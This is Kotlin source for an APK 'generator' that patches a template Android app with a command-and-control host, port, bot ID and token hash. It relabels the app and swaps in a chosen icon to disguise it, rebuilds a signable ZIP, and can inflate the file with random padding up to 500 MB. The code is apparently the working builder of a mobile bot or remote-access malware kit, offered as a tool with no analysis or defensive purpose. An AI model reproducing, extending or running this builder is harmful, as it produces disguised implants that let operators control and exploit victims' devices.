package com.godseye.generator

import java.io.*
import java.util.zip.*

/**
 * Takes the template base.apk from assets, patches all embedded config
 * and identity tokens, re-zips with correct alignment, injects an icon
 * into every mipmap-* slot, and optionally pads the final APK to a
 * caller-specified size.
 *
 * Padding strategy: we append a STORED ZIP entry named "assets/pad.bin"
 * containing pseudo-random bytes.  Random bytes compress very poorly so
 * the entry doesn't shrink, and they look plausible in a hex dump.
 * The entry is properly aligned and the central-directory / EOCD are
 * rewritten so the APK is still a valid ZIP and can be signed.
 */
object ApkPatcher {

    private const val ALIGN_GENERAL = 4
    private const val ALIGN_SO      = 4096

    fun patch(templateBytes: ByteArray, spec: PatchSpec): ByteArray {

        // ── 1. Parse and patch all existing entries ───────────────────────
        data class Entry(val name: String, val data: ByteArray, val method: Int)
        val entries = mutableListOf<Entry>()

        ZipInputStream(templateBytes.inputStream()).use { zip ->
            var ze = zip.nextEntry
            while (ze != null) {
                val raw     = zip.readBytes()
                val patched = patchEntry(ze.name, raw, spec)
                val method  = if (needsStored(ze.name)) ZipEntry.STORED else ZipEntry.DEFLATED
                entries.add(Entry(ze.name, patched, method))
                zip.closeEntry()
                ze = zip.nextEntry
            }
        }

        // ── 2. Inject icon into every mipmap density slot ─────────────────
        if (spec.iconPng != null) {
            val densities = listOf(
                "res/mipmap-mdpi-v4/ic_launcher.png",
                "res/mipmap-hdpi-v4/ic_launcher.png",
                "res/mipmap-xhdpi-v4/ic_launcher.png",
                "res/mipmap-xxhdpi-v4/ic_launcher.png",
                "res/mipmap-xxxhdpi-v4/ic_launcher.png",
                "res/mipmap-anydpi-v26/ic_launcher.png"
            )
            val existing = entries.map { it.name }.toSet()
            densities.forEach { path ->
                if (path in existing) {
                    val idx = entries.indexOfFirst { it.name == path }
                    if (idx >= 0) entries[idx] = Entry(path, spec.iconPng, ZipEntry.STORED)
                } else {
                    entries.add(Entry(path, spec.iconPng, ZipEntry.STORED))
                }
            }
        }

        // ── 3. Build the ZIP manually with correct alignment ──────────────
        val finalBuf = ByteArrayOutputStream(templateBytes.size + 65536)
        val cos      = CountingOutputStream(finalBuf)
        val dos      = DataOutputStream(cos)

        val centralDir = ByteArrayOutputStream()
        val cdos        = DataOutputStream(centralDir)
        var entryCount  = 0

        fun writeEntry(name: String, data: ByteArray, method: Int) {
            val nameBytes = name.toByteArray(Charsets.UTF_8)
            val crc = CRC32().also { it.update(data) }.value

            val alignment = alignmentFor(name, method)
            val headerBase = 30 + nameBytes.size
            val dataOffset = headerBase.toLong() + cos.count
            val padding = if (alignment > 1 && method == ZipEntry.STORED) {
                val rem = dataOffset % alignment
                if (rem == 0L) 0 else (alignment - rem).toInt()
            } else 0
            val extraField = ByteArray(padding)

            val compressedData: ByteArray
            val compMethod: Short
            if (method == ZipEntry.STORED) {
                compressedData = data
                compMethod = 0
            } else {
                val defBuf = ByteArrayOutputStream()
                val def = DeflaterOutputStream(defBuf, Deflater(Deflater.DEFAULT_COMPRESSION, true))
                def.write(data); def.finish(); def.close()
                compressedData = defBuf.toByteArray()
                compMethod = 8
            }

            val localHeaderOffset = cos.count

            // Local file header
            dos.writeInt(0x04034b50.toInt())
            dos.writeShort(20)
            dos.writeShort(0)
            dos.writeShort(compMethod.toInt())
            dos.writeShort(0); dos.writeShort(0)
            dos.writeInt(crc.toInt())
            dos.writeInt(compressedData.size)
            dos.writeInt(data.size)
            dos.writeShort(nameBytes.size)
            dos.writeShort(extraField.size)
            dos.write(nameBytes)
            dos.write(extraField)
            dos.write(compressedData)
            dos.flush()

            // Central directory entry
            cdos.writeInt(0x02014b50.toInt())
            cdos.writeShort(20); cdos.writeShort(20)
            cdos.writeShort(0)
            cdos.writeShort(compMethod.toInt())
            cdos.writeShort(0); cdos.writeShort(0)
            cdos.writeInt(crc.toInt())
            cdos.writeInt(compressedData.size)
            cdos.writeInt(data.size)
            cdos.writeShort(nameBytes.size)
            cdos.writeShort(0); cdos.writeShort(0)
            cdos.writeShort(0); cdos.writeShort(0)
            cdos.writeInt(0)
            cdos.writeInt(localHeaderOffset.toInt())
            cdos.write(nameBytes)
            entryCount++
        }

        entries.forEach { writeEntry(it.name, it.data, it.method) }

        // ── 4. Size padding ───────────────────────────────────────────────
        if (spec.targetSizeBytes > 0) {
            // Estimate final size: current bytes + CD + EOCD (22 bytes) + pad entry overhead (~50 bytes)
            val overhead = centralDir.size() + 22 + 50 + "assets/pad.bin".toByteArray().size
            val needed   = spec.targetSizeBytes - cos.count - overhead
            if (needed > 0) {
                // Fill with pseudo-random bytes — compresses to ~100% so STORED keeps the size honest
                val padData = generatePadding(needed)
                writeEntry("assets/pad.bin", padData, ZipEntry.STORED)
            }
        }

        // ── 5. Central directory + EOCD ───────────────────────────────────
        cdos.flush()
        val cdBytes  = centralDir.toByteArray()
        val cdOffset = cos.count
        dos.write(cdBytes)
        dos.writeInt(0x06054b50.toInt())
        dos.writeShort(0); dos.writeShort(0)
        dos.writeShort(entryCount); dos.writeShort(entryCount)
        dos.writeInt(cdBytes.size)
        dos.writeInt(cdOffset.toInt())
        dos.writeShort(0)
        dos.flush()

        return finalBuf.toByteArray()
    }

    // ── Per-entry patching ────────────────────────────────────────────────

    private fun patchEntry(name: String, data: ByteArray, spec: PatchSpec): ByteArray {
        return when {
            name == "assets/config.json"                        -> patchConfig(data, spec)
            name.startsWith("res/values") && name.endsWith("strings.xml") -> patchStrings(data, spec)
            name == "AndroidManifest.xml"                       -> ManifestPatch.patch(data, spec)
            name.startsWith("res/mipmap") && name.endsWith(".png")
                && spec.iconPng != null                         -> spec.iconPng
            else                                                -> data
        }
    }

    private fun patchConfig(data: ByteArray, spec: PatchSpec): ByteArray {
        var s = data.toString(Charsets.UTF_8)
        s = s.replace("\"__C2_HOST__\"",  "\"${spec.c2Host}\"")
        s = s.replace("\"CHANGE_ME\"",    "\"${spec.c2Host}\"")
        s = s.replace("__C2_HOST__",       spec.c2Host)
        s = s.replace("__BOT_ID__",        spec.botId)
        s = s.replace("__GEN_ID__",        spec.genId)
        s = s.replace("__TOKEN_HASH__",    spec.tokenHash)
        s = Regex("\"c2_port\"\\s*:\\s*\\d+").replace(s, "\"c2_port\": ${spec.c2Port}")
        s = Regex("\"scheme\"\\s*:\\s*\"[^\"]*\"").replace(s, "\"scheme\": \"${spec.scheme}\"")
        return s.toByteArray(Charsets.UTF_8)
    }

    private fun patchStrings(data: ByteArray, spec: PatchSpec): ByteArray {
        var s = data.toString(Charsets.UTF_8)
        s = s.replace("__APP_NAME__",  spec.appLabel)
        s = s.replace("\${APP_NAME}", spec.appLabel)
        return s.toByteArray(Charsets.UTF_8)
    }

    // ── Padding ───────────────────────────────────────────────────────────

    /**
     * Generate [size] bytes of pseudo-random data using XorShift64.
     * Avoids java.util.Random overhead on large sizes.
     * Result is incompressible (entropy ≈ 8 bits/byte).
     */
    private fun generatePadding(size: Long): ByteArray {
        val buf = ByteArray(size.coerceAtMost(500_000_000L).toInt()) // 500 MB hard cap
        var state = System.nanoTime() or 1L
        var i = 0
        while (i < buf.size) {
            state = state xor (state shl 13)
            state = state xor (state ushr 7)
            state = state xor (state shl 17)
            val chunk = minOf(8, buf.size - i)
            for (b in 0 until chunk) {
                buf[i++] = ((state ushr (b * 8)) and 0xFF).toByte()
            }
        }
        return buf
    }

    // ── Helpers ───────────────────────────────────────────────────────────

    private fun needsStored(name: String): Boolean =
        name.endsWith(".so") ||
        name == "resources.arsc" ||
        (name.startsWith("assets/") && !name.endsWith(".json"))

    private fun alignmentFor(name: String, method: Int): Int {
        if (method != ZipEntry.STORED) return 1
        return if (name.endsWith(".so")) ALIGN_SO else ALIGN_GENERAL
    }
}

// ── CountingOutputStream ──────────────────────────────────────────────────

private class CountingOutputStream(out: OutputStream) : FilterOutputStream(out) {
    var count: Long = 0L
        private set
    override fun write(b: Int)                       { out.write(b); count++ }
    override fun write(b: ByteArray, off: Int, len: Int) { out.write(b, off, len); count += len }
    override fun write(b: ByteArray)                 { out.write(b); count += b.size }
}
